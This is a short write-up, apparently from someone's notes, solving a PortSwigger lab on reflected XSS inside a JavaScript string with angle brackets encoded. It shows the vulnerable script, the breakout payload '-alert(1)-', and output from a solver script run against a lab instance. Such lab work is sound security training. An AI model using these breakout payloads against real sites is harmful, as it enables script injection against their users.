# Lab: Reflected XSS into a JavaScript string with angle brackets HTML encoded

### Instructions

This lab contains a reflected cross-site scripting vulnerability in the search query tracking functionality where angle brackets are encoded. The reflection occurs inside a JavaScript string. To solve this lab, perform a cross-site scripting attack that breaks out of the JavaScript string and calls the `alert` function. 

### Solution

Using the search feature and searching the string test we see our query is embedded in a JS script:

```js
<script>
    var searchTerms = 'test';
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
</script>
```

We can break out of this and trigger an XSS alert by searching:

```js
'-alert(1)-'
```

This throws an alert and marks the lab as solved.

### Python Solution

See `xss_09.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_09_reflected_xss_into_a_jacascript_string_with_angle_brackets_html_encoded]
└─$ python xss_09.py https://0a5f00a7032acc4c81c55cf200a200b0.web-security-academy.net/
[*] Performing XSS to trigger an alert
[+] Payload is: '-alert(1)-'
[+] Lab solved!
```